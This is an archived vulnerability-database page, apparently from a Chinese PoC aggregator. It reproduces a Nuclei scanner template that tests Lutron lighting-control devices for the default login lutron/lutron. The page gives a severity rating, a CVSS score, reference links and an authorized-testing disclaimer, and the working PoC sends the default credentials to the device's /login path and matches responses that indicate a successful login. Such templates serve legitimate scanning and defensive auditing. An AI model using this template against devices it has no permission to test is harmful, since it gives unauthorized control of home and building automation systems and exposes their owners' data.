---
title: 'lutron-default-login: Lutron - Default Account'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Lutron
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/lutron/lutron-default-login.yaml
biupoc_url: https://poc.biu.life/ti/qu-APq2_nHIuubb0B80YKepbYZ96PxKppyH2RBH-qDY7YasT_kt8KGiiqZF-O9on7EfYoPrRJVRKA7VYjNc
references:
- https://www.c4forums.com/forums/topic/25084-lutron-default-login/
- https://s4e.io/tools/lutron-default-login-scanner
- https://assets.lutron.com/a/documents/040383.pdf
- https://www.lutron.com/TechnicalDocumentLibrary/040249.pdf
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/lutron/lutron-default-login.yaml
- https://assets.lutron.com/a/documents/josh.ai_lutron_white_paper.pdf
- http://www.elanportal.com/supportdocs/catalog/Lutron%20Homeworks%20QS.pdf
- https://community.openhab.org/t/lutron-homeworks-binding-offline-configuration-error/97130
- https://www.reddit.com/r/Lutron/comments/1feliff/setting_telnet_usernamepassword_for_ra2_select/
---

# lutron-default-login: Lutron - Default Account

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qu-APq2_nHIuubb0B80YKepbYZ96PxKppyH2RBH-qDY7YasT_kt8KGiiqZF-O9on7EfYoPrRJVRKA7VYjNc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Lutron
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Multiple Lutron devices contain a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: lutron-default-login

info:
  name: Lutron - Default Account
  author: geeknik
  severity: critical
  description: Multiple Lutron devices contain a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.lutron.com
    - https://vulners.com/openvas/OPENVAS:1361412562310113206
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-1391
  metadata:
    max-request: 1
  tags: default-login,lutron,iot,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/login?login={{username}}&password={{password}}"

    attack: pitchfork
    payloads:
      username:
        - lutron
      password:
        - lutron

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "LUTRON"
          - "DeviceIP"
          - "Get Database Info as XML"
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022053091d7d262010c241f0c56f17cbe600fb9c5264b0162b984e9ac2cd63875f710221008d9aafda4080f53ff10f2760b345a7d54d74584edd7c29f27508a35dbfd0961e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_lutron-default-login-lutron-default-account.yaml`](../../pocs/2025/2025_lutron-default-login-lutron-default-account.yaml)


## 参考链接

- https://www.c4forums.com/forums/topic/25084-lutron-default-login/
- https://s4e.io/tools/lutron-default-login-scanner
- https://assets.lutron.com/a/documents/040383.pdf
- https://www.lutron.com/TechnicalDocumentLibrary/040249.pdf
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/lutron/lutron-default-login.yaml
- https://assets.lutron.com/a/documents/josh.ai_lutron_white_paper.pdf
- http://www.elanportal.com/supportdocs/catalog/Lutron%20Homeworks%20QS.pdf
- https://community.openhab.org/t/lutron-homeworks-binding-offline-configuration-error/97130
- https://www.reddit.com/r/Lutron/comments/1feliff/setting_telnet_usernamepassword_for_ra2_select/
